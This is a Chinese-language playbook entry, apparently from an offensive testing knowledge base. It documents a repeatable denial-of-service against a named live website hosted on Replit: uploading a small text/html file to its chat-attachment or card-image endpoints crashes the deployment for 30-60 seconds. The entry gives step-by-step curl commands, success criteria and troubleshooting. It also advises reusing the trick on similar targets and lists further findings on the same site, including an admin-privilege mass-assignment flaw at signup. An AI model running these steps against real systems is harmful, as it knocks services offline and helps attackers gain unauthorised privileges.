# 上传 text/html 到图片/聊天附件接口 → Replit 部署崩溃 502 → 整站中断 30-60s（单账号可重复触发 DoS）

## 适用面
- 目标形态：Replit 部署的 SPA（Express 后端），HTTPS 经 Replit 边缘代理（502 页面为 Replit 边缘文案 "The deployment could not be reached"）。
- 已验证入口（两个均触发）：
  - `POST /api/chat/upload-attachment`（聊天附件上传）
  - `POST /api/upload-card-image`（卡图上传）
- 触发条件：任意已注册**普通账号**会话即可，无特权要求；单个 105 字节的 text/html 文件足够。
- 效果：该请求返回 HTTP 502（部署不可达），随后**整站** HTTPS 连接失败（curl exit 35 / HTTP 000）约 30-60 秒，Replit 平台自动重启恢复。同一普通账号可反复触发 → 周期性服务中断（DoS，severity low 但稳定复现，两次独立复现均成立）。

## 前置条件
1. 普通账号会话（Cookie `connect.sid=<REDACTED>`），注册接口自助可得。
2. 本地两个文件：
   - `t.png`：正常 png（对照组）
   - `qa.html`：任意 text/html 内容（105 字节即可）

## 复现步骤（curl 直连，务必 `--noproxy '*'` 排除本机代理干扰）

```bash
# 步骤 0 —— 对照组：证明接口可用且要求登录（png 应成功）
curl -sk --noproxy '*' -w '\nHTTP %{http_code}\n' \
  -b 'connect.sid=<REDACTED>' \
  -F 'file=@t.png;type=image/png;filename=b_attach.png' \
  'https://swapnivo.org/api/chat/upload-attachment'
# → 200 {"url":"/api/files/chat/<uuid>/<ts>_b_attach.png","type":"image","filename":"b_attach.png"}

# 步骤 1 —— 触发：同一接口换 text/html
curl -sk --noproxy '*' -w '\nHTTP %{http_code}\n' \
  -b 'connect.sid=<REDACTED>' \
  -F 'file=@qa.html;type=text/html;filename=qa_probe2.html' \
  'https://swapnivo.org/api/chat/upload-attachment'
# → HTTP/2 502，body: The deployment could not be reached
#   关键特征：不是 400/415 校验错误 —— 服务端未对上传内容/类型做安全处理即处理，
#   直接把部署进程打死（Replit 边缘因此报 deployment unreachable）

# 步骤 2 —— 验证整站中断
curl -sk --noproxy '*' -o /dev/null -w '%{http_code}\n' 'https://swapnivo.org/'
# → 000（curl: (35) SSL connect error）；30-60s 后重试 → 200，len≈4569

# 步骤 3 —— 验证是进程重启而非账号封禁（同一会话仍有效）
curl -sk --noproxy '*' -b 'connect.sid=<REDACTED>' 'https://swapnivo.org/api/auth/user'
# → 200 {"id":"<uid>","email":"<测试账号邮箱>",...}
```

## 判据（成立需同时满足 4 条）
1. text/html 上传返回 **502 + "The deployment could not be reached"**（而非 400/415 校验错误）；
2. 紧接的整站 GET 出现 **SSL connect error / HTTP 000**（连接层失败，不是应用层 5xx）；
3. 约 **30-60 秒内自动恢复** 200（Replit 平台自动重启）；
4. png 对照组上传 200 并回显 `/api/files`（或 `/uploads`）路径，排除接口本身坏掉。

## 失败时的常见原因
- 返回 400/415 而非 502：目标已加 MIME/内容校验，或该目标并非 Replit 部署（无边缘 502 语义）。
- 上传返回 200 但站点不中断：该入口已修复（可能改为仅落盘/异步处理）。
- curl 一直 000 不恢复：先做三出口对照（参考 KB「目标不可达的三出口对照诊断法」）排除我方出口被封；Replit 平台自身故障期也会整站 502，此时 png 对照组同样失败，说明与本漏洞无关。
- 502 来自本机 mitm 代理而非目标：改 `--noproxy '*'` 直连再判，避免代理抖动污染判定。

## 复用提示
- 打同类「Replit 部署 + 带文件上传的普通功能」目标时，可在拿到普通账号后第一轮就测一发 text/html（低成本、高信息量）：既测 DoS 面，也顺带确认该上传接口是否有 MIME 校验（有没有 400/415）。
- 触发后有 30-60s 整站不可用窗口：**触发前先把其它验证任务做完**，避免把自己的扫描队列打断；同任务内安排在最后执行。

## 同目标关联情报（同批已验证）
- `/api/signup` 批量赋值 isAdmin=true（KB id=749）；
- 前端 Vite bundle 泄露 Drizzle ORM 完整 schema（KB id=752）；
- 负面：signup 批量赋值无授权红利已证否（KB id=751）。
- 异类同果先例：jnd28.online POST /api/chase threshold 类型混淆单请求 DoS（KB id=616），机制不同（JSON 类型混淆 vs 上传内容处理），可互相印证「单请求打崩后端进程→502→短暂不可用」这一判据模式。